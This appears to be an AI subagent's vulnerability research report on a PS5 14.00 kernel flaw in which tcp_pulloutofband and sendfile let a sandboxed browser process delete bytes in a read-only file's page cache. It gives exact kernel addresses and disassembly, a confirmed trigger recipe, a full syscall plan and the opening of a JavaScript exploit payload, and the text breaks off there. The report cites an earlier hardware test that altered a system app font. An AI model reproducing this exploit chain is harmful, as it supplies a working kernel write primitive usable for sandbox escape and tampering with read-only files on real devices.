# Subagent report — CVE-2026-127748 on PS5 14.00: `tcp_pulloutofband` + `sendfile` page-cache write

**Date:** 2026-12-01
**Target:** retail PS5 14.00 (`26.06-14.00.00`), WebContent (uid 1, `is_in_sandbox=1`)
**Kernel image:** `dump/kernel_1400/kernel_1400.elf` (text base `0xffffffff80210000`,
VA→file = `VA - 0xffffffff80210000 + 0x10000`)
**Scope:** verification + probe design. Only this report was written. Nothing
was committed, pushed, uploaded or published.

**Verdict: the vulnerable code is present at `0xffffffff809eb210` and is
reachable from WebContent. The primitive is already confirmed on hardware
(probe64/65, 2026-11-30): a deterministic 1-byte deletion in a read-only
file's page cache at offset `sbytes & 0xffff`. This report adds the local
send-path evidence and a safer, self-owned scratch-object probe
(`payload.probe198.js`, designed but not executed here).**

---

## 0. Evidence rules

- **Confirmed (local):** instruction bytes read out of the 14.00 image and
  disassembled with Capstone; addresses are file-backed text unless stated.
- **Confirmed (upstream):** FreeBSD `releng/11.4` source and the
  `SA-26:93` patch (2026-11-17).
- **Confirmed (hardware):** probe64/65 result recorded in
  `research/hardware_results.md` and `PAGE_CACHE_WRITE_CONFIRMED.md`.
- **Hypothesis:** explicitly labelled.

---

## 1. Kernel verification

### 1.1 `tcp_pulloutofband` — `0xffffffff809eb210`

The function is exactly the 11.4 shape. The entry was found from the caller
(§1.2); the panic branch loads the `"tcp_pulloutofband"` string at
`0xffffffff8154049a` (`0x809eb252: lea rsi,[rip+0xb55241]`), which independently
identifies the function.

Key disassembly (Intel syntax, bytes quoted where useful):

```
809eb210  55                          push rbp
809eb211  4889e5                      mov  rbp, rsp
809eb214  53                          push rbx
809eb215  50                          push rax
809eb216  4889d3                      mov  rbx, rdx            ; m
809eb219  0fb75612                    movzx edx, word [rsi+12h] ; th->th_urp
809eb21d  01ca                        add  edx, ecx            ; cnt = off + urp
809eb21f  ffca                        dec  edx                 ; cnt = off + urp - 1
809eb221  781e                        js   panic
809eb223  89d0                        mov  eax, edx
loop:
809eb230  2b4318                      sub  eax, [rbx+18h]      ; cnt - m_len
809eb233  7c32                        jl   found               ; m_len > cnt
809eb235  780a                        js   panic
809eb237  488b1b                      mov  rbx, [rbx]          ; m = m->m_next
809eb23a  89c2                        mov  edx, eax            ; cnt -= m_len
809eb23c  4885db                      test rbx, rbx
809eb23f  75ef                        jne  loop
809eb241  ...                         panic path
found:
809eb267  488b7f18                    mov  rdi, [rdi+18h]      ; so->?
809eb26b  488b4310                    mov  rax, [rbx+10h]      ; m->m_data
809eb26f  89d1                        mov  ecx, edx            ; cnt
809eb271  f7d2                        not  edx
809eb273  488b7f30                    mov  rdi, [rdi+30h]      ; tp
809eb277  440fb60408                  movzx r8d, byte [rax+rcx] ; *cp
809eb27c  488d3408                    lea  rsi, [rax+rcx]      ; dst = cp
809eb280  448887fd000000              mov  [rdi+0fdh], r8b     ; tp->t_iobc
809eb287  808ffc00000001              or   byte [rdi+0fch], 1   ; TF_OOB
809eb28e  488d7c0801                  lea  rdi, [rax+rcx+1]    ; src = cp+1
809eb293  035318                      add  edx, [rbx+18h]      ; len = m_len-cnt-1
809eb296  e87565a7ff                  call 0xffffffff80461810  ; bcopy
809eb29b  ff4b18                      dec  dword [rbx+18h]     ; m_len--
809eb29e  f6431d02                    test byte [rbx+1dh], 2   ; M_PKTHDR
809eb2a2  7403                        je   ret
809eb2a4  ff4b30                      dec  dword [rbx+30h]     ; m_pkthdr.len--
809eb2a7  4883c408 / 5b / 5d / c3    add rsp,8; pop rbx; pop rbp; ret
```

`0xffffffff80461810` is `bcopy` (called as `bcopy(src, dst, len)`; the same
target is reached from `tcp_output` and the `mbuf` helpers). The loop is the
11.4 source:

```c
int cnt = off + th->th_urp - 1;
while (cnt >= 0) {
    if (m->m_len > cnt) {
        char *cp = mtod(m, caddr_t) + cnt;
        struct tcpcb *tp = sototcpcb(so);
        tp->t_iobc = *cp;
        tp->t_oobflags |= TCPOOB_HAVEDATA;
        bcopy(cp+1, cp, (unsigned)(m->m_len - cnt - 1));
        m->m_len--;
        if (m->m_flags & M_PKTHDR) m->m_pkthdr.len--;
        return;
    }
    cnt -= m->m_len;
    m = m->m_next;
    if (m == NULL) break;
}
panic("tcp_pulloutofband");
```

**No writability test exists.** The only tests in the function are the loop
bounds (`js`/`jl`) and `M_PKTHDR` (`test byte [rbx+1dh],2`). There is no
`test byte [rbx+1dh],8` (M_RDONLY), no `M_WRITABLE()` refcount check, and no
call to `m_unshare`/`m_makewritable`/`m_copym` on the non-writable path. The
2026 fix adds exactly that `M_WRITABLE(m)` branch; 14.00 predates it.

The mbuf layout used by this code is the FreeBSD 11.x layout:

| field | offset |
|---|---:|
| `m_next` | `0x00` |
| `m_nextpkt` | `0x08` |
| `m_data` | `0x10` |
| `m_len` | `0x18` |
| `m_type:8, m_flags:24` | `0x1c` |
| `m_pkthdr.len` | `0x30` |
| `m_ext` (this build) | `0x78` |
| `m_ext.ext_count` | `0x78` |
| `m_ext.ext_buf` | `0x80` |
| `m_ext.ext_size` | `0x88` |
| `m_ext.ext_type:8, ext_flags:24` | `0x8c` |
| `m_ext.ext_free` | `0x90` |
| `m_ext.ext_arg1` | `0x98` |
| `m_ext.ext_arg2` | `0xa0` |

The `m_ext` offset `0x78` (rather than 11.4's `0x20` for a non-PKTHDR mbuf)
is confirmed independently by `mb_free_ext` at `0xffffffff806329e0`:

```
806329eb  8b878c000000      mov  eax, [rdi+8ch]   ; ext_type/ext_flags
806329f4  488d4778          lea  rax, [rdi+78h]   ; &ext_count
806329f8  f7c100010000      test ecx, 100h        ; EXT_FLAG_EMBREF
80632a4a  ...               mov r15,[rbx+90h]     ; ext_free
80632a80  ...               mov rsi,[rbx+98h]     ; ext_arg1
80632a87  ...               mov rdx,[rbx+a0h]     ; ext_arg2
```

### 1.2 Caller: `tcp_do_segment` — `0xffffffff809e8140`

`tcp_do_segment(m, th, so, tp, drop_hdrlen, tlen, iptos, ti_locked)` is at
`0xffffffff809e8140`. Prologue: `push rbp; mov rbp,rsp; push r15/r14/r13/r12/rbx;
sub rsp,0xb8`; it stores `drop_hdrlen` at `[rbp-0xc0]`, `tp` in `rbx`, `so` in
`r12`, `m` in `r15`, and keeps `th` in `rsi`.

The urgent-data block and the only call to `tcp_pulloutofband`:

```
809e9a30  0fb74612          movzx eax, word [rsi+12h]   ; th->th_urp
809e9a34  3b45bc            cmp  eax, [rbp-44h]         ; tlen
809e9a37  0f87dcfdffff      ja   809e9819              ; urp > tlen: skip
809e9a3d  488b8568ffffff    mov  rax, [rbp-98h]         ; so
809e9a44  f6400901          test byte [rax+9], 1        ; SO_OOBINLINE (0x100)
809e9a48  0f85cbfdffff      jne  809e9819              ; inline: skip
809e9a4e  488bbd68ffffff    mov  rdi, [rbp-98h]         ; so
809e9a55  8b8d40ffffff      mov  ecx, [rbp-c0h]         ; drop_hdrlen
809e9a5b  4c89fa            mov  rdx, r15               ; m
809e9a5e  e8ad170000        call 0xffffffff809eb210     ; tcp_pulloutofband
809e9a63  e9b1fdffff        jmp  809e9819
```

This is the 11.4 condition:

```c
if (th->th_urp <= (u_long)tlen && !(so->so_options & SO_OOBINLINE))
        tcp_pulloutofband(so, th, m, drop_hdrlen);
```

`tcp_do_segment` is reached from `tcp_input` at `0xffffffff809e6130` through
the TCP function block: `call r15` at `0x809e7150` after loading the
`tfb_tcp_do_segment` slot. `tcp_input` is the IPv4/IPv6 TCP `pr_input`
handler, so every inbound TCP segment on the loopback pair reaches it.

`tcp_reass` is at `0xffffffff80c5d3e0` (its `__func__` string is referenced at
`0x80c5d4ad`). It is **not** on the urgent path: the pull-out happens in
`tcp_do_segment` *before* `m_adj(m, drop_hdrlen)` and before the segment is
handed to reassembly. `tcp_reass` is only relevant if one wants to reason
about the post-shift stream; the memory write itself does not need it.

### 1.3 Send side: `tcp_output` truncates the urgent pointer with no clamp

`tcp_output` is at `0xffffffff80e915f0` (`tp` in `rdi`, `tp->t_inpcb` at
`[rdi+0x30]`, `inp_socket` at `[inp+0x58]`). The urgent-pointer code is:

```
80e92a17  8b4354            mov  eax, [rbx+54h]      ; tp->snd_up
80e92a1a  2b4350            sub  eax, [rbx+50h]      ; - tp->snd_nxt
80e92a1d  85c0              test eax, eax
80e92a1f  7e0e              jle  80e92a2f
80e92a21  66410f38f14612    movbe word [r14+12h], ax ; th->th_urp = (u16)dif
80e92a28  41804e0d20        or   byte [r14+0dh], 20h ; TH_URG
80e92a2d  eb06              jmp  80e92a35
80e92a2f  8b4348            mov  eax, [rbx+48h]      ; else snd_up = snd_una
80e92a32  894354            mov  [rbx+54h], eax
```

This is the 11.4 source:

```c
if (SEQ_GT(tp->snd_up, tp->snd_nxt)) {
    th->th_urp = htons((u_short)(tp->snd_up - tp->snd_nxt));
    th->th_flags |= TH_URG;
} else
    tp->snd_up = tp->snd_una;
```

There is no `if (difference < 65536)` guard. The 32-bit difference is simply
truncated to 16 bits and stored with `movbe`. That truncation is the wrap that
makes the trigger work: when the urgent byte is more than 64 KiB beyond the
current send position, `th_urp` becomes a small value that points *backwards*
into data already queued.

### 1.4 `sendfile` / `sf_buf` path in 14.00

`sendfile` is syscall 393, seven arguments, handler `0xffffffff80a429b0`
(confirmed in `dump/sysent_1400.csv`). The handler:

- checks `uap->offset >= 0` (`0x80a429d3`),
- parses `sf_hdtr` with `copyin`/`copyinuio` (`0x80990020`),
- calls `fget_read(td, fd, CAP_PREAD, &fp)` at `0xffffffff8093a4c0`
  (`0x80a42ab1`), i.e. it requires `CAP_READ|CAP_SEEK` on the file,
- calls `fo_sendfile` through `f_ops->fo_sendfile` at `+0x50`
  (`0x80a42ad9: mov r15,[rax+50h]`), whose generic wrapper is
  `0xffffffff80937700`,
- copies `sbytes` out and drops the file reference.

`vn_sendfile` is at `0xffffffff80a413e0` (the large function ending before
the `sys_sendfile` entry at `0x80a429b0`). Its first dispatch is the file
type:

```
80a4140d  0fb74720      movzx eax, word [rdi+20h] ; fp->f_type
80a41411  83f801        cmp   eax, 1              ; DTYPE_VNODE
80a41414  0f84ab000000  je    80a414c5
80a4141a  83f808        cmp   eax, 8              ; DTYPE_SHM
80a4141d  0f854e010000  jne   80a41571
```

So **both vnode-backed files and POSIX shm objects are valid sendfile
sources**; this is important for the probe design in §4.

The page loop builds one mbuf per page. The decisive instructions around the
sf_buf attachment (`r15` = the newly allocated mbuf) are:

```
80a4205f  4181e0ff3f0000    and  r8d, 3fffh        ; off & PAGE_MASK
80a42085  b800400000        mov  eax, 4000h        ; PAGE_SIZE
80a4208a  482b8520feffff    sub  rax, [rbp-1e0h]   ; PAGE_SIZE - (off & PAGE_MASK)
...
80a420cf  c1e014            shl  eax, 14h          ; (nios ? M_NOTREADY : 0)
80a420d2  0d00090000        or   eax, 900h         ; M_EXT | M_RDONLY (<<8)
80a420d7  898510feffff      mov  [rbp-1f0h], eax
...
80a42190  49899780000000    mov  [r15+80h], rdx    ; ext_buf = sf_buf_kva(sf)
80a4219e  41c7878800000000400000  mov dword [r15+88h], 4000h ; ext_size = PAGE_SIZE
80a421a9  4d89b798000000    mov  [r15+98h], r14    ; ext_arg1 = sf
80a421be  498997a0000000    mov  [r15+a0h], rdx    ; ext_arg2 = sfs
80a421dc  41898f8c000000    mov  [r15+8ch], ecx    ; ext_type=2, ext_flags=1
80a421e3  41c7477801000000  mov  dword [r15+78h], 1 ; ext_count = 1
80a421f1  41094f1c          or   [r15+1ch], ecx    ; m_flags |= 900h
80a42227  49894f10          mov  [r15+10h], rcx    ; m_data = sf_buf_kva + page off
80a4223d  41894718          mov  [r15+18h], eax    ; m_len  = xfsize(...)
```

At `0x80a421dc` the value is `0x102` (EXT_SFBUF = 2, EXT_FLAG_EMBREF = 1);
`ecx` at `0x80a421f1` is the `0x900` computed at `0x80a420d2`, i.e.
`M_EXT (0x1) | M_RDONLY (0x8)` shifted into the 24-bit `m_flags` field of the
32-bit `m_type/m_flags` word. `M_RDONLY` is therefore set on the sendfile
mbuf **by design**.

The `sf_buf_kva` computation at `0x80a4214b..0x80a42190` uses the direct-map
base `0xffff800000000000` and the vm_page field at `[r14+0x30]`; it is the
KVA of the page-cache page, not a copy.

### 1.5 `m_copym` shares the `M_EXT` buffer and preserves `M_RDONLY`

`tcp_output` does not hand the sendfile mbuf directly to IP for a multi-mbuf
segment; it calls `m_copy(mb, moff, len)` for the data chain. `m_copym` is at
`0xffffffff80c28e20`. The M_EXT branch (which turns the receive-side mbuf into
a second reference to the same sf_buf page) is:

```
80c28f67  b900010000        mov  ecx, 100h          ; M_EXT (<<8)
80c28f6c  410b4d1c          or   ecx, [r13+1ch]     ; n->m_flags
80c28f70  41894d1c          mov  [r13+1ch], ecx
80c28f74  4123571c          and  edx, [r15+1ch]     ; m->m_flags & mask
80c28f78  09ca              or   edx, ecx
80c28f7a  4189551c          mov  [r13+1ch], edx    ; n->m_flags |= m->m_flags & M_RDONLY
80c28f7e  41f6878d00000001  test byte [r15+8dh], 1  ; m->ext_flags & EMBREF
80c28f8d  49894578          mov  [r13+78h], rax    ; n->ext_count = &m->ext_count
80c28f91  4180a58d000000fe  and  byte [r13+8dh], 0feh ; clear EMBREF in n
80c28f99  8b08              mov  ecx, [rax]
80c28f9b  83f901            cmp  ecx, 1
80c28fa0  ff00              inc  dword [rax]        ; refcount 1 -> 2
80c28fa4  f0830001          lock add dword [rax], 1 ; else atomic increment
```

The `edx` mask at `0x80c28f74` is the `M_RDONLY` bit (`0x800` in the 32-bit
word); the code explicitly copies it to the new mbuf. The new mbuf's
`m_data = m->m_data + off` and `m_len = min(len, m->m_len - off)` are set
earlier in the loop. The receive-side segment therefore references the same
`sf_buf` KVA, with `M_EXT|M_RDONLY` set. When `tcp_pulloutofband` performs
`bcopy(cp+1, cp, ...)`, it writes through that mapping into the page cache.

`mb_free_ext` (`0xffffffff806329e0`) is the matching free path; it uses the
same `ext_count` at `0x78` and `ext_flags` at `0x8c/0x8d`, so the refcount
sharing is confirmed from both sides.

### 1.6 Address table

| object | address | note |
|---|---|---|
| `tcp_pulloutofband` | `0xffffffff809eb210` | vulnerable; no `M_WRITABLE` |
| `bcopy` | `0xffffffff80461810` | called at `0x809eb296` |
| `tcp_do_segment` | `0xffffffff809e8140` | urgent call at `0x809e9a5e` |
| `tcp_input` | `0xffffffff809e6130` | TCP `pr_input`; `tfb_tcp_do_segment` call at `0x809e7150` |
| `tcp_output` | `0xffffffff80e915f0` | `th_urp` truncation at `0x80e92a21` |
| `tcp_reass` | `0xffffffff80c5d3e0` | not on the urgent path |
| `sys_sendfile` (393) | `0xffffffff80a429b0` | 7 args, handler in `sysent_1400.csv` |
| `fget_read` | `0xffffffff8093a4c0` | `CAP_READ|CAP_SEEK` |
| `fo_sendfile` wrapper | `0xffffffff80937700` | `f_ops->fo_sendfile` at `+0x50` |
| `vn_sendfile` | `0xffffffff80a413e0` | DTYPE_VNODE/SHM dispatch |
| `m_copym` | `0xffffffff80c28e20` | shares M_EXT, preserves M_RDONLY |
| `mb_free_ext` | `0xffffffff806329e0` | confirms `m_ext` at `0x78` |

### 1.7 Page size is 16 KiB in this build

The sendfile extent and the xfsize arithmetic use `0x4000` and `0x3fff`:

- `0x80a4205f`: `and r8d, 0x3fff` = `off & PAGE_MASK`;
- `0x80a42085`: `mov eax, 0x4000` = `PAGE_SIZE`;
- `0x80a4219e`: `m_ext.ext_size = 0x4000`.

So the VM page (and the sf_buf mapping) is **16 KiB**, not 4 KiB. The
collateral of a shift is the rest of the *mbuf that carries the segment*, whose
length is bounded by the TCP segment size, not necessarily the whole 16 KiB
page. `PAGE_CACHE_WRITE_CONFIRMED.md` says "the rest of the 4 KiB page"; the
binary evidence says the backing page is 16 KiB, so that sentence should be
re-read as "the rest of the segment mbuf" (up to 16 KiB). This does not change
the confirmed primitive; it changes the amount of collateral and the
target-offset reasoning.

---

## 2. Reachability from WebContent

### 2.1 Syscall table (`dump/sysent_1400.csv`)

| syscall | num | narg | handler | role |
|---|---:|---:|---|---|
| `read` | 3 | 3 | `0xffffffff806f4a60` | read back / compare |
| `write` | 4 | 3 | `0xffffffff806f4fc0` | create the pattern |
| `open` | 5 | 3 | `0xffffffff80b05710` | fallback scratch file / app asset |
| `close` | 6 | 1 | `0xffffffff80938250` | close sender / scratch fd |
| `chmod` | 15 | 2 | `0xffffffff80b08450` | 0444 on a regular scratch file |
| `recvfrom` | 29 | 6 | `0xffffffff8073b200` | drain receiver |
| `accept` | 30 | 3 | `0xffffffff807399f0` | accept loopback peer |
| `getsockname` | 32 | 3 | `0xffffffff8073b960` | ephemeral port |
| `socket` | 97 | 3 | `0xffffffff80738280` | AF_INET stream |
| `connect` | 98 | 3 | `0xffffffff80739bd0` | 127.0.0.1 |
| `bind` | 104 | 3 | `0xffffffff80738e10` | 127.0.0.1:0 |
| `setsockopt` | 105 | 5 | `0xffffffff8073b4f0` | SNDBUF/RCVBUF/RCVTIMEO |
| `listen` | 106 | 2 | `0xffffffff80739160` | listen |
| `fchmod` | 124 | 2 | `0xffffffff80b08650` | 0444 on a shm fd |
| `sendto` | 133 | 6 | `0xffffffff8073a480` | `MSG_OOB = 0x1` |
| `sendfile` | 393 | 7 | `0xffffffff80a429b0` | sf_buf-backed page |
| `lseek` | 478 | 3 | `0xffffffff80b073c0` | seek scratch object |
| `ftruncate` | 480 | 2 | `0xffffffff806f5980` | size the shm object |
| `shm_open` | 482 | 3 | `0xffffffff80a1c0d0` | self-owned scratch object |
| `shm_unlink` | 483 | 1 | `0xffffffff80a1c560` | cleanup / fresh name |

`MSG_OOB` is `0x0001`; `SOL_SOCKET` is `0xffff`; `SO_SNDBUF`/`SO_RCVBUF` are
`0x1001`/`0x1002`; `SO_RCVTIMEO` is `0x1006`.

### 2.2 Sandbox notes

- **Loopback TCP works.** probe64/65 used `socket(AF_INET, SOCK_STREAM)`,
  `bind(127.0.0.1:0)`, `listen`, `getsockname`, `connect`, `accept`, and the
  whole chain completed. `sendfile` returned 0 and `sbytes=0x154e8`.
- **`sendfile` works on a vnode fd opened `O_RDONLY`.** The handler uses
  `fget_read(... CAP_PREAD)`, so the fd only needs read+seek rights; no
  write permission on the file is required. This is the core of the bug.
- **`sendfile` also accepts `DTYPE_SHM`** (`vn_sendfile` at `0x80a4141a`
  compares `f_type == 8`). A POSIX shm object is therefore a self-owned,
  size-controlled sendfile source and avoids the writable-directory problem.
- **No writable filesystem directory has been found from WebContent.**
  probe90 exhausted `/tmp`, `/user`, `/dev/shm`, `/data`, `/user/home` for
  AF_UNIX `bind` (which needs write permission); probe54's `/system_tmp` and
  `/user/home` attempts produced no confirmed write. The confirmed page-cache
  work used a read-only app asset (`/RY4BD8rpuW/common/font/SST-Roman.otf`).
  This is the main constraint on the "create a scratch file, chmod 0444"
  requirement; see §4.2.
- **`shm_open` is a named Sony syscall with a `/SceWebCore/` prefix**
  (`0x80a1c0d0`; see `research/subagent_sony_syscall_audit.md`). The wrapper
  builds a prefixed path and the object is created through the shm namespace.
  It is reachable in the syscall table; whether the sandbox auth predicate
  allows `O_CREAT` for this name must be probed, not assumed.
- **Capabilities.** `sendfile` needs `CAP_READ|CAP_SEEK` on the file and
  `CAP_SEND` on the socket. Both are normal rights for an fd the process
  opened/created itself. There is no `cap_enter` in the harness path; the
  Sony sandbox is a separate path policy layer.
- **`sendfile`'s 7th argument (`flags`) is on the stack.** The harness
  supports this with `stack_args:[0]` and the corrected `pop_rdi` bridge
  (probe48/probe50+). The old pre-fix chain returned through a stage address
  and died; do not use it.

### 2.3 Hardware confirmation (existing result)

probe64/65 (2026-11-30) are the authoritative hardware evidence:

```
sendfile(font, 0x20001) -> 0, sbytes = 0x154e8
send("A", 1, MSG_OOB)
drain receiver
file offset 0x54e8:  before  ... fb 3a f9 ...
                     after   ...    3a f9 ...   (byte deleted, tail shifted)
0x54e8 == sbytes & 0xffff
```

This is the same function and the same missing check verified above. The
primitive is deterministic: one byte deleted at
`target = sbytes & 0xffff`, with the rest of the carrying mbuf shifted left by
one. The page cache is coherent, so a fresh `open`/`read` sees the change.
`PAGE_CACHE_WRITE_CONFIRMED.md` records the full before/after windows and the
calibration at `0x5ffe` (last two bytes of a page).

---

## 3. Exact trigger shape and constraints

### 3.1 The naive shape does not work

The earlier `kernel_landscape_1400.md` §3.1 proposal was:

```
sendfile(fd, s, 0, 1000, ...) ; send(s, "A", 1, MSG_OOB) ; send(s, filler, 100)
```

That cannot corrupt the page. The urgent byte is appended *after* the 1000
file bytes. If sendfile already sent the 1000 bytes, the OOB byte is the first
byte of its own mbuf; `th_urp = 1`, `cnt = drop_hdrlen`, the loop consumes the
header mbuf and lands at offset 0 of the **OOB mbuf**, and
`m_len - cnt - 1 = 1 - 0 - 1 = 0`. If sendfile's data and the OOB byte are in
one segment, `th_urp = 1001`, `cnt` lands on the OOB byte in its own mbuf, and
the length is again 0. A page-sized sendfile leaves the OOB byte at the mbuf
boundary. The earlier report's own caveat ("page-sized sendfile leaves the OOB
byte at the mbuf boundary and the bcopy length is 0") is correct for that
shape; the shape itself is wrong.

### 3.2 The working shape: a large sendfile still in flight

The confirmed shape is the FreeBSD regression test:

1. Loopback TCP pair.
2. Sender `SO_SNDBUF = nbytes + 65536` (queue the whole file without blocking).
3. Receiver `SO_RCVBUF = 65536` (keep most of the file in flight).
4. `sendfile(fd, sender, 0, nbytes, NULL, &sbytes, 0)` with a file larger than
   the initial in-flight window (the confirmed font was `0x154e8` bytes).
5. `send(sender, "A", 1, MSG_OOB)` while the file is still queued.
6. `close(sender)` (orderly FIN; do not set `SO_LINGER 0`).
7. Drain the receiver with repeated `recv` until EOF/0. The drain opens the
   window and drives `tcp_output` over the queued sf_buf pages.

The OOB byte is at stream offset `S` (where `S = sbytes`). At the moment it is
queued, `snd_up = snd_una + sbavail = S + 1`. For a segment whose start
`snd_nxt` is more than 64 KiB behind `snd_up`, `tcp_output` stores
`th_urp = (S + 1 - snd_nxt) & 0xffff`. The receiver sees a small `th_urp`,
passes the `th_urp <= tlen` test, and `tcp_pulloutofband` removes the byte at

```
file offset = snd_nxt + th_urp - 1
            = snd_nxt + ((S + 1 - snd_nxt) mod 65536) - 1
            = S - 65536          (for one wrap)
            = S & 0xffff         (for 65536 < S < 131072)
```

That byte is inside an sf_buf-backed mbuf (the file data), not the OOB mbuf.
The trailing bytes of that mbuf are shifted left; the last byte is duplicated.
The OOB byte itself is still consumed later at the real `S`, but the damage is
already done at `S - 65536`.

### 3.3 Target formula and the initial-window constraint

- `target = sbytes & 0xffff` for `65536 < sbytes < 131072`.
- For a larger `S`, the first usable wrap still maps to `S mod 65536`; the
  exact target is the byte at `S - m*65536` for the wrap that is processed
  while the stream is still in flight.
- The target must be **beyond the data already sent before the OOB byte is
  queued**. The confirmed font test modified `0x54e8` but not `0x2ffe`/`0x3000`;
  the boundary is between those. Treat targets `>= 0x5000` as the safe window
  for the confirmed socket options.
- The target must be in an sf_buf-backed segment. The confirmed calibration
  found `0x5000` backed and early pages not; this is consistent with the
  initial cwnd/window having already flushed the early pages before
  `snd_up` was set. There is no reason the *file* page itself is special; the
  constraint is "not already sent".
- `sendfile` must not return a partial `sbytes` for a different reason. Use
  `nbytes = 0` (send to EOF) or `nbytes = file_size`, and a send buffer at
  least `file_size + 65536`. If `sbytes` is short, the target moves to
  `sbytes & 0xffff` for the bytes actually sent.

### 3.4 Minimal recipe

```
S = 0x154e8                       # confirmed; target 0x54e8
sender:   SO_SNDBUF = S + 0x10000
receiver: SO_RCVBUF = 0x10000 (optionally SO_RCVTIMEO = 1 s)
sendfile(fd, sender, 0, S or 0, NULL, &sbytes, 0)   # sbytes == S
send(sender, "A", 1, MSG_OOB)
close(sender)
recv(receiver, buf, 0x4000, 0) x 9   # drain until 0 / EAGAIN
re-read file at 0x54e8; expect one byte deleted and the tail shifted
```

Do not send a filler after the OOB byte; it is unnecessary and changes the
urgent accounting. The regression test sends a suffix only to verify the
stream, not to trigger the bug.

---

## 4. Probe design: `payload.probe198.js`

**Goal:** prove the primitive on a self-owned, read-only scratch object with
no system files and no crash. Positive = first mismatch at `sbytes & 0xffff`
with a shifted run, not a panic.

### 4.1 Safety

- Only the object created by the probe is sent and re-read.
- No `/system`, `app0`, library, config or font path is used.
- The only kernel write is the in-bounds `bcopy` inside the receive mbuf; the
  probe does not need a crash or a second bug.
- `SO_RCVTIMEO` bounds the drain so a failed setup cannot hang the chain.
- The scratch object is unlinked at the start and end; a fresh name avoids
  reusing a page that a previous run already shifted.

### 4.2 Scratch object: shm first, writable path second

The literal "create a file, chmod 0444, open O_RDONLY" is currently blocked by
the absence of a confirmed writable directory (§2.2). The probe therefore tries,
in order:

1. **POSIX shm (preferred).**
   `shm_open("/probe198", O_CREAT|O_RDWR, 0600)` → `ftruncate(S)` → write the
   repeating pattern in 0x8000 chunks → `fchmod(fd, 0444)` → `close` →
   `shm_open("/probe198", O_RDONLY, 0)` → `sendfile`. `vn_sendfile` accepts
   `DTYPE_SHM` (`0x80a4141a`), and the shm object's pages go through the same
   `sendfile_swapin`/`sf_buf_alloc` path. This is a true process-owned scratch
   object, not a system file.
2. **Writable filesystem path (if one is discovered).**
   `/system_tmp/probe198.bin`, the randomized app data dir, or `/user/home`:
   `open(O_CREAT|O_RDWR|O_TRUNC, 0600)`, `ftruncate`, write, `fchmod(0444)`,
   `close`, `open(O_RDONLY)`. This is the exact requested shape.
3. **Abort.** If neither works, beacon `P198_NO_SCRATCH` and stop. Do **not**
   silently fall back to a system font/library. A read-only app asset is only
   acceptable as a manual, operator-approved fallback (that is what probe64/65
   did), and it is not "safe scratch".

If `shm_open` is denied, the probe result is still useful: it separates
"sandbox blocks the scratch object" from "the primitive is absent".

### 4.3 Syscall plan (one round)

`poc_prepare()` is deliberately not used. The harness's `native_syscall()`
inside `poc_prepare()` hits `NATIVE_RETURN_ADDRESS` (probe45/probe99: the
captured `[rsp]` is not a code address; the stack-capture path only works at
the boot call site). All setup therefore lives in the linear `poc_run()` plan,
which is the shape that probe46/64/65 proved.

Expected fds on the current harness (probe64/65 shape): `srv=5`, `cli=8`,
`conn=9`, `shm=10`. If the base shifts, use the dynamic-fd variant in §4.4.

| # | call | args | expected |
|---:|---|---|---|
| 0 | `shm_unlink` 483 | `"/probe198"` | cleanup |
| 1 | `socket` 97 | `2,1,0` | `srv` (5) |
| 2 | `bind` 104 | `srv, 127.0.0.1:0, 16` | 0 |
| 3 | `listen` 106 | `srv, 1` | 0 |
| 4 | `getsockname` 32 | `srv, saOut, &len` | 0, port in `saOut` |
| 5 | `socket` 97 | `2,1,0` | `cli` (8) |
| 6 | `connect` 98 | `cli, saOut, 16` | 0 |
| 7 | `accept` 30 | `srv, 0, 0` | `conn` (9) |
| 8 | `shm_open` 482 | `"/probe198", O_CREAT\|O_RDWR=0x202, 0600` | `fd` (10) |
| 9 | `ftruncate` 480 | `fd, S` | 0 |
| 10 | `write` 4 | `fd, pat, 0x8000` | 0x8000 |
| 11 | `write` 4 | `fd, pat, 0x8000` | 0x8000 |
| 12 | `write` 4 | `fd, pat, S-0x10000` | `0x54e8` |
| 13 | `fchmod` 124 | `fd, 0444` | 0 (soft; ignore error) |
| 14 | `close` 6 | `fd` | 0 |
| 15 | `shm_open` 482 | `"/probe198", O_RDONLY=0, 0` | `fd` (10) |
| 16 | `setsockopt` 105 | `cli, SOL_SOCKET, SO_SNDBUF, &(S+0x10000), 4` | 0 |
| 17 | `setsockopt` 105 | `conn, SOL_SOCKET, SO_RCVBUF, &0x10000, 4` | 0 |
| 18 | `setsockopt` 105 | `conn, SOL_SOCKET, SO_RCVTIMEO, &{1s,0}, 16` | 0 |
| 19 | `sendfile` 393 | `fd, cli, 0, S, NULL, &sbytes` + `stack_args:[0]` | 0, `sbytes=S` |
| 20 | `sendto` 133 | `cli, oob, 1, MSG_OOB=1, NULL, 0` | 1 |
| 21 | `close` 6 | `cli` | 0 |
| 22 | `recvfrom` 29 x9 | `conn, drain, 0x4000, 0, NULL, 0` | data then 0/EAGAIN |
| 23 | `lseek` 478 | `fd, 0, 0` | 0 |
| 24 | `read` 3 | `fd, after, 0x8000` | 0x8000 |
| 25 | `shm_unlink` 483 | `"/probe198"` | 0 |

The file size is `S = 0x154e8`; the pattern repeats every 0x8000, so the
expected byte at file offset `i` is `pat[i & 0x7fff]`. The target
`0x54e8` lies in the first 0x8000 chunk. The three writes are
`0x8000 + 0x8000 + 0x54e8 = S`.

### 4.4 Dynamic-fd variant (recommended if the base shifts)

The harness's fd base is not stable across runs (probe90). If the one-round
plan is not chosen, split it into rounds and read the previous round's results
with `POC_PREV`:

- **R0:** `shm_unlink`; `shm_open(create)`; `socket`. Save the two fds from
  `POC_PREV[1]`, `POC_PREV[2]`.
- **R1:** `ftruncate/write/fchmod/close` on the shm fd; `bind/listen/
  getsockname` on `srv`; `socket` for `cli`. Save `cli` and `srv`.
- **R2:** `connect(cli, saOut)`; `accept(srv)`; `shm_open(O_RDONLY)`;
  `setsockopt`s. Save `conn` and the read fd.
- **R3:** `sendfile`; `sendto(MSG_OOB)`; `close(cli)`; 9 `recvfrom`.
- **R4:** 9 more `recvfrom`; `lseek(0)`; `read(after)`.
- **R5:** compare in `poc_run` (the buffer is from R4) or in `poc_finish`;
  beacon.

Within one round, a prior result can also be used through the `raw` plan:
`pop rdi, <slot>; mov edi,[rdi]; ret` then the next stub, as probe150/probe196
do. That is the robust one-round form if a hardcoded base is unacceptable.

### 4.5 Payload skeleton

```js
// payload.probe198.js - CVE-2026-127748 safe scratch-object probe.
// One round. Expected fd base: srv=5, cli=8, conn=9, shm=10.
// If the base shifted, use the POC_PREV variant (SS4.4), not this plan.
const P198_S = 0x154e8;
const P198_TARGET = P198_S & 0xffff;   // 0x54e8
const P198_CHUNK = 0x8000;
